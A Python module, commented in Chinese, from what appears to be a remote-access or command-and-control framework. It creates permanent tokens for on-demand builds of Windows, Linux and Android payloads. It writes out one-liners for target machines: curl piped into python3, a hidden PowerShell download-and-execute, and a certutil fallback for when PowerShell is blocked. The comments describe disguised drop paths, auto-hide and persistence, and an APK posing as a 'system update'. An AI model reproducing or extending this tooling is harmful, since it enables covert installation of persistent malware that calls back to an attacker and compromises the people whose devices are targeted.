# -*- coding: utf-8 -*-
"""一行命令现构建：模板校验、token 生命周期、长期可用模板与上传命令模板。

流程：POST /api/bootstrap 只保存构建模板；目标机 GET /b/<token> 时才调用
现有 builder 生成全新 build_id 的产物，响应流发送成功后删除服务器产物，
只保留 builds 表中的身份记录供载荷回连校验。
"""
import json
import os
import secrets
import threading
import time

from ..common.config import BuildSpec
from . import logs as yj_logs

# 用户要求 一行命令长期可用：不设过期时间、不限使用次数。
# DB 里 exp=0 表示永不过期，left=-1 表示无限次；旧有限 token 仍兼容。
PERMANENT_TTL = 0
UNLIMITED_USES = -1
LANGS = {"cs": "cs", "linux": "linux", "sh": "linux", "elf": "linux", "apk": "apk"}
_EXT = {"cs": ".exe", "linux": ".py", "apk": ".apk"}
_BUILD_SEM = threading.BoundedSemaphore(2)


def resolve_reuse_build(srv, rb):
    """把 reuse_build（build_id hex 或名称）解析成 (build_id_hex, build_token_hex)。"""
    rb = str(rb or "").strip()
    if not rb:
        return None
    rec = srv.store.get_build(rb.lower()) if len(rb) == 32 else None
    if rec is None:
        stem = os.path.splitext(os.path.basename(rb.replace("\\", "/")))[0]
        for b in srv.store.list_builds():
            if b.get("name") in (rb, stem):
                rec = b
                break
    if rec is None:
        return None
    try:
        meta = json.loads(rec.get("meta") or "{}")
        bid = bytes.fromhex(str(rec.get("id") or ""))
        tok = bytes.fromhex(str(meta.get("build_token") or ""))
    except Exception:
        return None
    if len(bid) != 16 or len(tok) != 32:
        return None
    return bid.hex(), tok.hex()


def prepare_spec(srv, raw):
    """校验并清洗 /api/bootstrap 的构建参数（不调用 builder）。"""
    if not isinstance(raw, dict):
        raise ValueError("请求体必须是 JSON 对象")
    cand = dict(raw)
    for k in ("ttl", "uses", "server_pub", "server_pub_b64", "server_p256_pub_b64",
              "build_id", "build_token", "build_id_hex", "build_token_hex"):
        cand.pop(k, None)
    rb = cand.get("reuse_build")
    if rb not in (None, ""):
        if not isinstance(rb, str):
            raise ValueError("reuse_build 必须是字符串")
        hit = resolve_reuse_build(srv, rb)
        if not hit:
            raise ValueError("reuse_build 不存在: %s" % rb)
        cand["reuse_build"] = hit[0]
    else:
        cand.pop("reuse_build", None)
    lang = str(cand.get("lang") or "cs").strip().lower()
    if lang not in LANGS:
        raise ValueError("未知 lang=%s，可选 cs / linux / apk" % lang)
    lang = LANGS[lang]
    host = cand.get("host")
    if not isinstance(host, str) or not host.strip():
        cand["host"] = (srv.cfg.get("default_payload_host") or "").strip()
    try:
        spec = BuildSpec(server_pub=srv.server_pub, **cand)
    except Exception as exc:
        raise ValueError("构建参数校验失败: %s" % exc)
    cand["name"] = spec.name
    cand["host"] = spec.host
    cand["lang"] = lang
    try:
        json.dumps(cand, ensure_ascii=False)
    except Exception as exc:
        raise ValueError("构建参数不可 JSON 序列化: %s" % exc)
    return cand, lang, spec.name


def _local_name(name, lang):
    return name + _EXT.get(lang, ".exe")


def download_filename(row):
    return _local_name(str(row.get("name") or "payload"), row.get("lang") or "cs")


def payload_commands(url, lang, local_name, name):
    """按 lang 生成目标机一行命令（纯展示，不参与服务端构建）。"""
    out = {}
    if lang == "linux":
        py = "python3"
        out["oneliner"] = "curl -fsSL %s | %s -" % (url, py)
        out["oneliner_save"] = (
            "curl -fsSL %s -o /tmp/.fcc.py && %s /tmp/.fcc.py" % (url, py))
        out["oneliner_install"] = "curl -fsSL %s | %s -" % (url, py)
        out["note"] = ("管道形态下 stub 会自动把 zipapp 落到 "
                       "~/.cache/fontconfig/ 并用 execv 接管，"
                       "因此 autohide / autopersist 依然生效。")
    elif lang == "apk":
        out["oneliner"] = "adb install -r %s" % url
        out["oneliner_save"] = (
            "curl -fsSL %s -o /tmp/.sys.apk && adb install -r /tmp/.sys.apk" % url)
        out["note"] = ("Android 无法管道执行，必须安装。已 root 或有 "
                       "adb 的机器用 adb install；否则把链接发到目标机"
                       "浏览器打开并允许「安装未知来源应用」。")
    else:
        out["oneliner"] = (
            "powershell -nop -w hidden -c \""
            "$u='%s';$p=Join-Path $env:TEMP '%s';"
            "iwr -UseBasicParsing $u -OutFile $p;"
            "Start-Process -FilePath $p\"" % (url, local_name))
        out["oneliner_save"] = out["oneliner"]
        out["oneliner_certutil"] = (
            "certutil -urlcache -split -f %s \"%%TEMP%%\\%s\" "
            "&& start \"\" \"%%TEMP%%\\%s\"" % (url, local_name, local_name))
        out["note"] = ("PowerShell 形态在 Win10/11 默认可用；"
                       "若目标禁用了 PowerShell，改用 certutil 备用行。")
    return out


def create_token(srv, raw, base_url):
    """保存长期构建模板；此阶段不调用任何 builder，过期/次数参数不再生效。"""
    spec, lang, name = prepare_spec(srv, raw)
    token = None
    # 永久链接按 (spec, lang, name) 幂等复用：控制台固定展示时反复刷新/重载
    # 都得到同一条命令，也不会每次输入都往 DB 里堆新 token。
    for row in srv.store.bootstrap_list():
        if row.get("lang") != lang or row.get("name") != name:
            continue
        if row.get("exp") != PERMANENT_TTL or row.get("left") != UNLIMITED_USES:
            continue
        try:
            if json.loads(row.get("spec") or "{}") == spec:
                token = row.get("token")
                break
        except Exception:
            continue
    if not token:
        token = secrets.token_urlsafe(24)
        now = int(time.time())
        srv.store.bootstrap_add(token, json.dumps(spec, ensure_ascii=False),
                                lang, name, now, PERMANENT_TTL, UNLIMITED_USES)
    base = (base_url or "").rstrip("/")
    url = base + "/b/" + token
    local_name = _local_name(name, lang)
    resp = {
        "token": token, "url": url, "expires_at": 0, "expires_in": 0,
        "ttl": 0, "uses": 0, "permanent": True, "unlimited": True,
        "lang": lang, "name": name,
        "download_url": url, "download_name": local_name,
        "share_ttl": 0, "share_uses": 0,
    }
    resp.update(payload_commands(url, lang, local_name, name))
    return resp


def list_tokens(srv):
    out = []
    for r in srv.store.bootstrap_list():
        left = r.get("left")
        exp = r.get("exp") or 0
        out.append({
            "token": r.get("token"), "lang": r.get("lang"), "name": r.get("name"),
            "created": r.get("created"), "expires_at": exp,
            "left": None if left is not None and left < 0 else left,
            "permanent": exp == 0,
            "unlimited": left is not None and left < 0,
            "in_flight": bool(r.get("in_flight")),
        })
    return out


def _unique_build_name(raw_name):
    base = str(raw_name or "yj")[:48].rstrip("._-") or "yj"
    return base + "_" + secrets.token_hex(4)


def build_once(srv, row):
    """按已 claim 的 token 行现构建；未指定 reuse_build 时用新的 build_id/token。"""
    try:
        spec = json.loads(row.get("spec") or "{}")
    except Exception as exc:
        raise RuntimeError("token 模板损坏: %s" % exc)
    if not isinstance(spec, dict):
        raise RuntimeError("token 模板损坏")
    lang = LANGS.get(str(row.get("lang") or spec.get("lang") or "cs").lower())
    if not lang:
        raise RuntimeError("未知构建轨")
    call = dict(spec)
    call["name"] = _unique_build_name(row.get("name") or spec.get("name"))
    rb = call.pop("reuse_build", "")
    if rb:
        hit = resolve_reuse_build(srv, rb)
        if not hit:
            raise RuntimeError("reuse_build 不存在: %s" % rb)
        call["build_id"] = bytes.fromhex(hit[0])
        call["build_token"] = bytes.fromhex(hit[1])
    if lang == "cs":
        call.setdefault("icon", "")
        call.setdefault("console", False)
        from .cs_builder import build_cs
        res = build_cs(srv, call)
    elif lang == "linux":
        from .linux_builder import build_linux
        res = build_linux(srv, call)
    else:
        call.setdefault("pkg", "com.android.systemupdate")
        call.setdefault("label", "系统更新")
        from .android_builder import build_apk
        res = build_apk(srv, call)
    if not isinstance(res, dict) or not res.get("path") or not os.path.isfile(res["path"]):
        raise RuntimeError("构建器未生成产物")
    if int(res.get("size") or 0) <= 0:
        raise RuntimeError("构建产物为空")
    return res


def derive_share_spec(srv, fp, kind):
    """为 /api/share 的已存在产物推导一份等价于最近一次构建的模板。

    旧 /api/share 只收 name，不给 host/port；从 builds 表取最近同名构建的
    meta（ builder 都登记了 host/port/transport/mode/lang）。找不到时退回
    当前配置默认值，token 仍可触发一次新构建。
    """
    filename = os.path.basename(fp or "")
    stem = filename
    for ext in (".exe", ".py", ".apk", ".dll", ".bin"):
        if stem.lower().endswith(ext):
            stem = stem[:-len(ext)]
            break
    spec = {"name": stem}
    lang_map = {"windows": "cs", "linux": "linux", "android": "apk"}
    try:
        for b in srv.store.list_builds():
            if b.get("name") != stem:
                continue
            meta = json.loads(b.get("meta") or "{}")
            for k in ("host", "port", "transport", "mode"):
                if meta.get(k) not in (None, ""):
                    spec[k] = meta[k]
            if meta.get("platform") == "android" or meta.get("lang") == "java":
                spec["lang"] = "apk"
            elif meta.get("lang") in ("cs", "linux", "apk"):
                spec["lang"] = meta["lang"]
            break
    except Exception:
        pass
    spec.setdefault("lang", lang_map.get(kind, "cs"))
    if not spec.get("host"):
        spec["host"] = (srv.cfg.get("default_payload_host") or "").strip()
    if not spec.get("port"):
        tr = spec.get("transport") or "tcp"
        port = srv.cfg.get({"tcp": "tcp_port", "http": "http_port",
                            "https": "https_port"}.get(tr, "tcp_port"))
        if port:
            spec["port"] = port
    return spec


def log_build(token, build_id, size, started, ok):
    try:
        yj_logs.get_logger("yitian.bootstrap").info(
            "bootstrap.build ok=%s build_id=%s size=%s" % (ok, build_id or "-", size or 0),
            extra={"event_type": "bootstrap.build", "token_prefix": (token or "")[:8],
                   "build_id": build_id or "", "size": int(size or 0),
                   "duration_ms": int((time.time() - started) * 1000)})
    except Exception:
        pass
